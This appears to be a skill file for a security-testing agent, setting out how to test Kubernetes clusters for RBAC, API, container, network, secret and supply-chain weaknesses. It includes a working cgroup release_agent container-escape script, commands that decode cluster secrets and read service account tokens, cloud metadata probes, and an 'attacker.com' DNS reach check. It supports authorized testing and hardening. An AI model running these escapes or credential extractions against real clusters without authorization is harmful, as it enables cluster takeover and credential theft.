---
name: kubernetes
description: Testing Kubernetes clusters — RBAC, exposed APIs, container escape, network policy coverage, secret handling, and supply chain
---

# Kubernetes Security Testing

A cluster offers a wide attacking surface: the API server, kubelet, etcd, and the
way workloads are configured. RBAC, network policies, and security contexts are
misconfigured often enough that privilege escalation, lateral movement, and full
cluster takeover follow routinely. This covers direct cluster access only. Where
Kubernetes is reached through SSRF, see the `ssrf` skill.

## Where to Look

**Scope**
- Kubernetes API server (typically port 6443 or 443)
- Kubelet API (port 10250 authenticated, port 10255 deprecated read-only)
- etcd (port 2379/2380, stores all cluster state including secrets)
- Cloud provider metadata endpoints reachable from pods
- Container runtimes (containerd, CRI-O) via socket access
- Service mesh sidecars and ingress controllers

**Entry Points**
- API server exposed with weak or anonymous authentication
- Pod compromised with a mounted service account token
- CI/CD runner holding cluster credentials (kubeconfig files, IRSA tokens)
- Management UIs left exposed (Kubernetes Dashboard, Rancher, ArgoCD)
- Node access via SSH, cloud instance metadata, or container escape

**Authentication Methods**
- Service account tokens, mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token`
- Client certificates from kubeconfig files, which turn up in CI/CD configs,
  home dirs, and cloud storage
- OIDC tokens, webhook tokens, and cloud provider IAM-to-K8s mappings (EKS IRSA,
  GKE Workload Identity)
- Anonymous access, on by default: unauthenticated requests arrive as
  `system:anonymous` / `system:unauthenticated` and get only the RBAC permissions
  explicitly bound to them, such as public discovery/info roles

## Vulnerabilities That Matter

### RBAC Misconfigurations

- ClusterRole/Role bindings carrying wildcards: `verbs: ["*"]`,
  `resources: ["*"]`
- `cluster-admin` attached to a service account that had no need of it
- `automountServiceAccountToken: true` (the default) on pods whose code never
  calls the API
- The `system:anonymous` or `system:unauthenticated` group bound to a permissive
  role
- Roles that hand out the `escalate`, `bind`, or `impersonate` verbs

**Test:**
```
kubectl auth can-i --list
kubectl auth can-i create pods --as=system:serviceaccount:default:default
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "system:anonymous")'
```

### Exposed APIs

- An API server running `--anonymous-auth=true` alongside permissive RBAC for
  anonymous users
- Kubelet read-only port 10255 answering on `/pods`, `/spec`, `/stats`
- etcd accepting connections with no client certificate authentication:
  `etcdctl get / --prefix --keys-only`
- Kubernetes Dashboard reachable through skip-login or a default token
- Metrics endpoints (`/metrics`, `/debug/pprof`) handing out internal state

**Test:**
```
curl -sk https://<api-server>:6443/api/v1/namespaces
curl -s http://<node-ip>:10255/pods
curl -s http://<node-ip>:10255/metrics
```

### Container Escapes

- `privileged: true` in securityContext gives away every Linux capability and
  all device access
- `hostPID: true` exposes `/proc` for host processes; `nsenter` then walks into
  the host namespace
- `hostNetwork: true` puts the pod on the host network stack
- A Docker/containerd socket mounted into the container (`/var/run/docker.sock`,
  `/run/containerd/containerd.sock`)
- `CAP_SYS_ADMIN` with unconfined AppArmor permits a mount namespace escape
  through cgroup release_agent
- A writable `hostPath` mount over `/`, `/etc`, or `/var/run`

**Test:**
```
# Check if running privileged
cat /proc/1/status | grep -i cap
# List host processes via hostPID
ls /proc/*/cmdline 2>/dev/null | head -20
# Check for mounted sockets
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# cgroup v1 release_agent escape (privileged + CAP_SYS_ADMIN)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit.sh" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit.sh && echo "ps aux > $host_path/out" >> /exploit.sh && chmod +x /exploit.sh
sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
```

### Network Policy Gaps

- Absent NetworkPolicy objects, every pod-to-pod conversation is permitted by
  default
- With no egress rules, a pod reaches cloud metadata, external C2, or internal
  services at will
- A policy selecting on a namespace label while ignoring label-squatting
- Egress rules that exempt DNS (port 53 UDP/TCP), which opens DNS tunneling

**Test:**
```
kubectl get networkpolicies --all-namespaces
# From inside a pod, test lateral reach
curl -s http://<other-pod-ip>:<port>/
curl -s http://169.254.169.254/latest/meta-data/
nslookup attacker.com
```

### Secret Management Issues

- Secrets stored in etcd as base64, unencrypted at rest unless somebody enabled
  it
- Secrets pushed in as environment variables, where `/proc/*/environ`,
  `docker inspect`, and crash dumps expose them
- ConfigMaps holding credentials, API keys, or connection strings
- Service account tokens auto-mounted into pods that never call the API
- Helm release secrets carrying full chart values, credentials among them

**Test:**
```
kubectl get secrets --all-namespaces -o json | jq '.items[].metadata.name'
kubectl get secret <name> -o json | jq '.data | map_values(@base64d)'
env | grep -iE 'password|key|token|secret|credential'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### Workload Misconfigurations

- Containers as root (`runAsUser: 0`, or no securityContext declared at all)
- `readOnlyRootFilesystem: true` left off
- No resource limits, so resource exhaustion and noisy-neighbor DoS stay open
- `allowPrivilegeEscalation: true`, which is the default
- `seccompProfile` or AppArmor annotations missing

**Test:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].securityContext'
kubectl get pods -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | .metadata.name'
```

### Supply Chain Risks

- Public registry pulls with no digest pinning, where `:latest` can move under
  you
- No signing and no admission policy (Kyverno, OPA Gatekeeper, Sigstore)
- Init containers or sidecar injectors pulling an image nobody vetted
- Helm charts from unverified repos, complete with post-install hooks
- CI/CD pipelines holding broad cluster access while scanning no images

**Test:**
```
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep -v '@sha256'
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep ':latest'
```

## Bypass Techniques

**Token Reuse**
- A service account token taken from one pod opens every API object that SA holds
  permission on
- CI/CD tokens often carry broad access: deploy, create, delete
- An expired token sometimes keeps working where token verification was
  misconfigured

**Label Manipulation**
- Once RBAC or NetworkPolicy selects on labels and the attacker can label their own
  pod, the restriction is bypassable
- Namespace labels that drive admission control are open to anyone holding
  `update` on namespaces

**Admission Webhook Bypass**
- Dry-run requests skip mutating webhooks
- Some webhooks inspect only specific API groups, leaving the rest unprotected
- Webhooks set to `failurePolicy: Ignore` bypass validation silently when they
  fail

**Kubelet Direct Access**
- The kubelet API on port 10250 accepts commands on its own, independent of the
  API server
- Reaching a node's kubelet means exec into any pod scheduled on that node
- Anonymous kubelet access: `curl -sk https://<node>:10250/runningpods/`

## Testing Methodology

1. **Enumerate access** - Pin down the auth context you already hold with
   `kubectl auth whoami` and `kubectl auth can-i --list`
2. **Map the cluster** - Pull namespaces, pods, services, nodes, and labels with
   `kubectl get all -A`
3. **Check RBAC** - Read ClusterRoleBindings and RoleBindings, looking for grants
   wider than the workload ever needed
4. **Probe APIs** - From your own context, check what you can reach: API server,
   kubelet, etcd, dashboard
5. **Inspect workloads** - Read securityContext, hostPID/hostNetwork, volume
   mounts, and image tags
6. **Test network reach** - From a compromised pod, probe neighbouring pods,
   services, metadata endpoints, and external hosts
7. **Extract secrets** - Enumerate secrets, env vars, mounted tokens, and Helm
   release values
8. **Escalate** - Chain what you hold: SA token + permissive RBAC -> create
   privileged pod -> node access -> cluster-admin
9. **Benchmark** - `kube-bench` for CIS compliance, `kubesec` for workload
   hardening scores, `trivy` for image CVEs

## Validation

1. Prove access past the intended scope: a secret read in another namespace, an
   exec into another team's pod
2. Walk the escalation route from initial access to elevated permission
   (SA token -> cluster-admin) and show each step
3. Show the credential extraction itself (token, kubeconfig), then verify it
   grants the access level you claim for it
4. For a container escape, show host filesystem reads or host process visibility,
   and nothing destructive
5. To confirm a NetworkPolicy gap, show a working connection across namespaces or
   to the metadata endpoint

## False Positives

- `kubectl auth can-i` says `yes`, but admission controllers or OPA policies
  constrain the service account anyway
- Kubelet port 10250 answers, but with 401/403: authentication is working as
  designed
- No NetworkPolicy in the namespace, yet the CNI enforces default-deny (Calico
  GlobalNetworkPolicy)
- Service account tokens are mounted but never used, and admission controllers
  block the abuse path
- `:latest` tags served from a private registry with immutable tags switched on

## Impact

- One careless RBAC binding or service account hands over the whole cluster
- Pod-to-pod traffic carries lateral movement across namespaces and workloads
- Metadata endpoint access from a pod reaches the cloud account (AWS keys, GCP
  tokens, Azure MSI)
- Compromised base images or Helm chart hooks carry a supply chain attack into
  the cluster
- Secrets, ConfigMaps, and persistent volumes leak data
- Clusters without resource quotas suffer denial of service through resource
  exhaustion

## Pro Tips

1. Begin with `kubectl auth can-i --list` to learn your blast radius before
   probing anything
2. Tokens under `/var/run/secrets/` are the first pivot out of any compromised
   pod
3. Test metadata endpoint access early: cloud credentials from pods are the
   quickest route to cluster-admin
4. Check access to the `kube-system` namespace; controllers living there often
   hold cluster-admin-equivalent permissions
5. `kube-bench` output is noisy, but it highlights the CIS benchmark failures that
   matter most
6. Container escapes via cgroup release_agent need `CAP_SYS_ADMIN` (through
   `privileged: true` or an explicit capability grant) along with permissive
   AppArmor/seccomp confinement
7. Helm release secrets (`sh.helm.release.v1.*`) in `kube-system` often carry
   credentials straight out of chart values
8. DNS from inside a pod exposes service names:
   `dig +short SRV *.*.svc.cluster.local`
9. While testing RBAC, try `--as=` impersonation to see what other service
   accounts can reach

## Summary

Kubernetes failures come in chains. One careless role binding or missing network
policy opens lateral movement, lateral movement yields secret extraction, and
secret extraction yields cloud credentials. Test the chain, not isolated findings.
Start from the auth context you hold, enumerate everything it reaches, then
escalate on purpose.
